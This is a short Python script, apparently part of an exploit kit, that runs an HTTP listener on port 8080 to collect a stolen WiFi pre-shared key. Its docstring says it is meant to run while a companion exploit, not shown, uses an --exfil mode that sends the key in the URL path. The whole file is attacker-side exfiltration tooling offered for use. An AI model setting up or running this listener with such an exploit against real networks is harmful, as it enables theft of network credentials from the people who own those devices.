#!/usr/bin/env python3
"""exfil_listener.py — HTTP exfil listener (the WiFi key travels in the URL path).

Run in its own terminal while the exploit runs with --exfil:

    python3 exfil_listener.py

It listens on 0.0.0.0:8080 and prints every GET with a timestamp. The PSK is the
path, e.g. GET /e/MySecretKey.
"""
from http.server import BaseHTTPRequestHandler, HTTPServer
from datetime import datetime


class H(BaseHTTPRequestHandler):
    def do_GET(self):
        print(f"{datetime.now().isoformat()} GET {self.path}", flush=True)
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"ok")

    def log_message(self, *a):
        pass


if __name__ == "__main__":
    print("[*] exfil listener on 0.0.0.0:8080 (Ctrl-C to stop)", flush=True)
    HTTPServer(("0.0.0.0", 8080), H).serve_forever()
